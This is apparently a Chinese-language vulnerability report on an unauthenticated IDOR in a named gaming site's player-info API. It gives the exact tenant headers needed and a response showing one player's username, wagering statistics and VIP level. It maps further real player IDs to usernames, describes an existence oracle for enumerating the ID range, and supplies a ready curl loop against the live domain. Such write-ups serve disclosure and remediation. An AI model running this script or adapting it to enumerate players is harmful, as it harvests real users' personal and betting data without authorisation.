# EaglePOP /api/web/player/info 未鉴权 IDOR（按任意 playerId 读他人档案）

## 结论
POST /api/web/player/info 不校验会话，服务端只依据 body 里的 playerId 查库返回玩家档案。
匿名（无 token / Cookie / Authorization）即可读取任意玩家数据，并可用「无 data」判定 id 是否存在（存在性 oracle）。

## 前置条件
- 目标域名 443 可达。
- 无需任何凭证。
- 必须带租户头：Tid: 11、Channel: 61002、Areacode: US、Language: en（错误租户会拿不到数据）。
- 本机有系统代理时，定性复测用 curl --noproxy '*'，避免代理缓存/错误边缘污染判据。

## 请求
POST /api/web/player/info HTTP/2
Host: <TARGET>
Content-Type: application/json
Tid: 11
Channel: 61002
Areacode: US
Language: en

{"playerId":110000425}

## 回显（实测）
{"code":0,"data":{"areaCode":"US","biggest":[1,1,0],"currentLevelValue":"0.00","experience":"263.9","headImg":"https://<TARGET>/uploadImage/headimg/ac.webp","hideInformation":1,"luckiest":[1,1,0],"nextLevelValue":"0.00","playerId":110000425,"statistics":[{"currency":"SC","totalBets":72,"totalWagered":"263.9","totalWins":16},{"currency":"GC","totalBets":0,"totalWagered":"0.00","totalWins":0}],"userName":"User115aDsvB","vipLevel":1},"message":"success","traceId":"..."}

其他 id 同样返回对应玩家：110000408→User112u10wB、110000426→User1146Y64A、110000432→User1181gFn7。

## 存在性 oracle
{"playerId":999999999} → {"code":0,"message":"success"}（无 data）
→ 可先枚举 110000xxx 号段，命中 data 的即为有效玩家，再逐个读取档案与投注统计。

## 缺参对照
{"playerId":null} 或空缺 → {"code":500,"message":"playerId must not be null"}
说明鉴权完全依赖 body 的 playerId，没有会话参与。

## 复现脚本
```bash
TARGET=eaglepop.us
for id in 110000425 110000408 110000426 110000432 999999999; do
  echo "== $id"
  curl -sS -X POST "https://$TARGET/api/web/player/info" \
    -H 'Content-Type: application/json' -H 'Tid: 11' -H 'Channel: 61002' \
    -H 'Areacode: US' -H 'Language: en' --data "{\"playerId\":$id}"
  echo
done
```

## 影响
- 水平越权读取他人用户名、投注总额/胜负统计、经验值、VIP 等级、性别/头像等档案字段。
- 存在性 oracle 支撑玩家 ID 批量枚举。
- 仅读侧信息泄露；未发现可写（改余额/出金）能力，出金链路未打通。
